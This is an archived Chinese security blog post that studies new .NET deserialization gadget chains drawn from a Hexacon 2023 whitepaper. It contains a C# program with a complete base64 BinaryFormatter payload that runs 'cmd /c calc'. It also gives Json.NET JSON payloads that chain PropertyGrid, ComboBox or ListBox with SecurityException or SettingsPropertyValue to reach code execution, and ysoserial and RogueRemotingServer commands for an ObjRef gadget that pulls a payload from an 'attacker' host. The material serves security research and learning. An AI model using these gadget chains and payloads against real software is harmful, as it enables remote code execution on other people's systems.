---
title: dotnet反序列化新链学习 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/dotnet-new-gadget
published_at: '2023-10-23'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- .NET
summary: '@chudyPB在Hexacon 2023会议上发布了他的dotnet反序列化的研究白皮书，一个长达124页的pdf，这是我看过最强的一篇关于dotnet序列化漏洞的文章。'
license: 版权归原作者所有
content_hash: sha256:754f4b63708507f2d90fad26e11421f720aa46241f7d32de2465599858a029da
---

> **原文标题**：dotnet反序列化新链学习 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/dotnet-new-gadget>
> **发布日期**：2023-10-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# dotnet反序列化新链学习

@chudyPB在Hexacon 2023会议上发布了他的dotnet反序列化的研究白皮书，一个长达124页的pdf，这是我看过最强的一篇关于dotnet序列化漏洞的文章。

Y4er2023年10月23日5 分钟阅读

[#.NET](/tags/.NET/)

文章目录

[不安全的序列化](#不安全的序列化)[SettingsPropertyValue](#settingspropertyvalue)[SecurityException](#securityexception)[CompilerResults](#compilerresults)[任意getter call](#任意getter-call)[PropertyGrid](#propertygrid)[ComboBox](#combobox)[ListBox](#listbox)[CheckedListBox](#checkedlistbox)[串起来](#串起来)[PropertyGrid + SecurityException](#propertygrid--securityexception)[ComboBox+SettingsPropertyValue](#comboboxsettingspropertyvalue)[其他gadget](#其他gadget)[ObjRef](#objref)[SSRF PictureBox](#ssrf-picturebox)[dotnet5](#dotnet5)[总结](#总结)

@chudyPB在Hexacon 2023会议上发布了他的dotnet反序列化的研究白皮书，一个长达124页的pdf，这是我看过最强的一篇关于dotnet序列化漏洞的文章。

chudyPB从SolarWinds的json.net反序列化出发，从反序列化到黑名单绕过，其中黑名单绕过用到了多个gadget，其中有SolarWinds代码库中的，也有三方库中的。通过不断的黑名单绕过，展示了SolarWinds的多个历史漏洞。

然后展示了Delta Electronics InfraSuite Device Master中MessagePack的反序列化漏洞，针对该产品的设计架构，然后引出一个更大的利用面，即反序列化的恶意对象如果被再次序列化也会触发某些恶意操作。

![image.png](./images/01.webp)

对我而言这是一个新的利用面：不安全的序列化（Insecure Serialization），发生在序列化阶段。

接着作者对Insecure Serialization展示了几个gadget，然后由于序列化阶段调用的是getter，所以作者又找了几个getter call的gadget，然后串起来成为新的反序列化gadget。接下来我将主要对这部分进行学习。

## 不安全的序列化

![image.png](./images/02.webp)

### SettingsPropertyValue

![image.png](./images/03.webp)

![image.png](./images/04.webp)

![image.png](./images/05.webp)

根据serializeAs进行`binaryformatter.deserialize()`，参数都是可控的。

写出对应代码测试一下

```csharp
using Newtonsoft.Json;
using System.Configuration;

namespace ConsoleApp2
{
    internal class Program
    {
        static void Main(string[] args)
        {
            SettingsProperty settingsProperty = new SettingsProperty("aa");
            settingsProperty.SerializeAs = SettingsSerializeAs.Binary;
            SettingsPropertyValue settingsPropertyValue = new SettingsPropertyValue(settingsProperty);
            settingsPropertyValue.Deserialized = false;
            // ysoserial.exe -c calc -g TextFormattingRunProperties -f binaryformatter
            settingsPropertyValue.SerializedValue = "AAEAAAD/////AQAAAAAAAAAMAgAAAF5NaWNyb3NvZnQuUG93ZXJTaGVsbC5FZGl0b3IsIFZlcnNpb249My4wLjAuMCwgQ3VsdHVyZT1uZXV0cmFsLCBQdWJsaWNLZXlUb2tlbj0zMWJmMzg1NmFkMzY0ZTM1BQEAAABCTWljcm9zb2Z0LlZpc3VhbFN0dWRpby5UZXh0LkZvcm1hdHRpbmcuVGV4dEZvcm1hdHRpbmdSdW5Qcm9wZXJ0aWVzAQAAAA9Gb3JlZ3JvdW5kQnJ1c2gBAgAAAAYDAAAAswU8P3htbCB2ZXJzaW9uPSIxLjAiIGVuY29kaW5nPSJ1dGYtMTYiPz4NCjxPYmplY3REYXRhUHJvdmlkZXIgTWV0aG9kTmFtZT0iU3RhcnQiIElzSW5pdGlhbExvYWRFbmFibGVkPSJGYWxzZSIgeG1sbnM9Imh0dHA6Ly9zY2hlbWFzLm1pY3Jvc29mdC5jb20vd2luZngvMjAwNi94YW1sL3ByZXNlbnRhdGlvbiIgeG1sbnM6c2Q9ImNsci1uYW1lc3BhY2U6U3lzdGVtLkRpYWdub3N0aWNzO2Fzc2VtYmx5PVN5c3RlbSIgeG1sbnM6eD0iaHR0cDovL3NjaGVtYXMubWljcm9zb2Z0LmNvbS93aW5meC8yMDA2L3hhbWwiPg0KICA8T2JqZWN0RGF0YVByb3ZpZGVyLk9iamVjdEluc3RhbmNlPg0KICAgIDxzZDpQcm9jZXNzPg0KICAgICAgPHNkOlByb2Nlc3MuU3RhcnRJbmZvPg0KICAgICAgICA8c2Q6UHJvY2Vzc1N0YXJ0SW5mbyBBcmd1bWVudHM9Ii9jIGNhbGMiIFN0YW5kYXJkRXJyb3JFbmNvZGluZz0ie3g6TnVsbH0iIFN0YW5kYXJkT3V0cHV0RW5jb2Rpbmc9Int4Ok51bGx9IiBVc2VyTmFtZT0iIiBQYXNzd29yZD0ie3g6TnVsbH0iIERvbWFpbj0iIiBMb2FkVXNlclByb2ZpbGU9IkZhbHNlIiBGaWxlTmFtZT0iY21kIiAvPg0KICAgICAgPC9zZDpQcm9jZXNzLlN0YXJ0SW5mbz4NCiAgICA8L3NkOlByb2Nlc3M+DQogIDwvT2JqZWN0RGF0YVByb3ZpZGVyLk9iamVjdEluc3RhbmNlPg0KPC9PYmplY3REYXRhUHJvdmlkZXI+Cw==";
            JsonConvert.SerializeObject(settingsPropertyValue, new JsonSerializerSettings() { TypeNameHandling = TypeNameHandling.All });
        }
    }
}
```

![image.png](./images/06.webp)

可以看到通过序列化调用getter时弹出了计算器

### SecurityException

![image.png](./images/07.webp)

![image.png](./images/08.png)

![image.png](./images/09.png)

![image.png](./images/10.webp)

朴实无华，但是在实际写的时候发现了问题。直接调用getter确实可以，但是通过json.net不行，究其原因发现json.net在序列化时，如果重写了序列化函数GetObjectData，则会调用该函数来序列化，binaryformatter也是一样。

![image.png](./images/11.webp)

所以不会触发getter。作者也写了限制

![image.png](./images/12.webp)

不过无所谓，可以和后面的任意getter call串起来。

### CompilerResults

dll加载，略

## 任意getter call

![image.png](./images/13.webp)

### PropertyGrid

他的SelectedObjects setter中可以调用obj的所有getter

```json
{
    "$type": "System.Windows.Forms.PropertyGrid, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
    "SelectedObjects": [
        {
            "your": "object"
        }
    ]
}
```

东西太多 直接看堆栈

```
System.Object System.ComponentModel.PropertyDescriptor::GetValue(System.Object)
System.Windows.Forms.PropertyGridInternal.GridEntry[]
System.Windows.Forms.PropertyGridInternal.GridEntry::GetPropEntries(System.Windows.Forms.PropertyGridInternal.GridEntry,System.Object,System.Type)
System.Boolean System.Windows.Forms.PropertyGridInternal.GridEntry::CreateChildren(System.Boolean)
System.Void System.Windows.Forms.PropertyGridInternal.GridEntry::Refresh()
System.Void System.Windows.Forms.PropertyGrid::UpdateSelection()
System.Void System.Windows.Forms.PropertyGrid::RefreshProperties(System.Boolean)
System.Void System.Windows.Forms.PropertyGrid::Refresh(System.Boolean)
System.Void System.Windows.Forms.PropertyGrid::set_SelectedObjects(System.Object[])
```

循环遍历SelectedObjects，然后调用object的所有getter

### ComboBox

```json
{
    "$type": "System.Windows.Forms.ComboBox, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
    "Items": [
        {
            "your": "obj"
        }
    ],
    "DisplayMember": "obj的成员名称",
    "Text": "whatever"
}
```

### ListBox

和ComboBox大同小异

```json
{
    "$type": "System.Windows.Forms.ListBox, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
    "Items": [
        {
            "your": "object"
        }
    ],
    "DisplayMember": "MaliciousMember",
    "Text": "whatever"
}
```

### CheckedListBox

和上面一样，不写了

## 串起来

- PropertyGrid+SecurityException
- PropertyGrid+SettingsPropertyValue
- ListBox+SecurityException
- ListBox+SettingsPropertyValue
- ComboBox+SecurityException
- ComboBox+SettingsPropertyValue
- CheckedListBox+SecurityException
- CheckedListBox+SettingsPropertyValue

写几个简单的

### PropertyGrid + SecurityException

```json
{
    "$type": "System.Windows.Forms.PropertyGrid, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
    "SelectedObjects": [
        {
            "$type": "System.Security.SecurityException",
            "ClassName": "System.Security.SecurityException",
            "Message": "Security error.",
            "Data": null,
            "InnerException": null,
            "HelpURL": null,
            "StackTraceString": null,
            "RemoteStackTraceString": null,
            "RemoteStackIndex": 0,
            "ExceptionMethod": null,
            "HResult": -2146233078,
            "Source": null,
            "WatsonBuckets": null,
            "Action": 0,
            "FirstPermissionThatFailed": null,
            "Demanded": null,
            "GrantedSet": null,
            "RefusedSet": null,
            "Denied": null,
            "PermitOnly": null,
            "Assembly": null,
            "Method": "base64-encoded-binaryformatter-gadget",
            "Method_String": null,
            "Zone": 0,
            "Url": null
        }
    ]
}
```

![image.png](./images/14.webp)

json.net对其进行处理时，会先把里层的SecurityException对象反序列化出来，然后把SecurityException对象传递给SelectedObjects的setter，这个setter可以调用SecurityException对象的getter，当执行到get_Method时就触发了BinaryFormatter rce。

由此，从setter->getter->rce的链串起来了。

### ComboBox+SettingsPropertyValue

```json
{
    "$type": "System.Windows.Forms.ComboBox, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
    "Items": [
        {
            "$type": "System.Configuration.SettingsPropertyValue, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
            "Name": "test",
            "IsDirty": false,
            "SerializedValue": {
                "$type": "System.Byte[], mscorlib",
                "$value": "base64-encoded-binaryformatter-gadget"
            },
            "Deserialized": false
        }
    ],
    "DisplayMember": "PropertyValue",
    "Text": "whatever"
}
```

![image.png](./images/15.webp)

同样setter->getter->rce

## 其他gadget

### ObjRef

今天才看到ysoserial.net新增了很多gadget，其中有一条类似于java中的jrmp client，找了找，原始的利用文章在这， <https://code-white.com/blog/2022-01-dotnet-remoting-revisited/>

利用也很简单

```cmd
# generate a SOAP payload for popping MSPaint
ysoserial.exe -f SoapFormatter -g TextFormattingRunProperties -o raw -c MSPaint.exe  > MSPaint.soap

# start server to deliver the payload on all interfaces
RogueRemotingServer.exe --wrapSoapPayload http://0.0.0.0/index.html MSPaint.soap

# test the ObjRef gadget with the target http://attacker/index.html
ysoserial.exe -f BinaryFormatter -g ObjRef -o raw -c http://attacker/index.html -t
```

通过Remoting来进行soap反序列化，其实也能用来做dnslog。

### SSRF PictureBox

![image.png](./images/16.webp)

![image.png](./images/17.webp)

比较可惜的是PictureBox没继承Serializable接口，不能被BinaryFormatter这种原生formatter序列化。

### dotnet5

白皮书最后提到了dotnet5的payload，我觉得都不太好用，需要启用wpf，或者需要PresentationFramework.dll，而且都是dll加载，不过也算是新的gadget了，记一下。

1. ObjectDataProvider
2. BaseActivationFactory
3. CompilerResults

## 总结

看我文章不如看原pdf。

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**Apache ActiveMQ RCE**](/posts/apache-activemq-rce/)

[下一篇 →**CVE-2023-42793 JetBrains TeamCity 权限绕过**](/posts/cve-2023-42793-jetbrains-teamcity-auth-bypass-rce/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年10月26日6 分钟阅读

## [dnlib使用](/posts/dnlib-usage/)

前言 看了老外的白皮书兴高采烈去挖洞了，然后发现人家挖洞是黑名单，我挖洞是白名单。需要自己找gadget，可是一个一个找构造函数、getter、setter是真的慢，干脆学一下 看能不能整个.net的tabby出来算求。

[#.NET](/tags/.NET/)[#dnlib](/tags/dnlib/)

[→](/posts/dnlib-usage/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月10日3 分钟阅读

## [Harmony dotnet中的动态patch](/posts/harmony-dotnet-patch/)

前言 想做一个类似于java agent的效果出来，hook某些函数来留后门。搜了一下有很多解决方案，但是都不友好。以下是其中一种Harmony框架的动态patch方案，这种方案更倾向于热更新。

[#.NET](/tags/.NET/)[#Harmony](/tags/Harmony/)

[→](/posts/harmony-dotnet-patch/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月24日13 分钟阅读

## [MessagePack-CSharp Typeless Mode Deserialization RCE](/posts/messagepack-csharp-typeless-mode-deserialization-rce/)

MessagePack-CSharp库对于动态类型的处理采用的是Typeless模式，对应的Resolver是TypelessContractlessStandardResolver。

[#RCE](/tags/RCE/)[#.NET](/tags/.NET/)[#MessagePack](/tags/MessagePack/)

[→](/posts/messagepack-csharp-typeless-mode-deserialization-rce/)
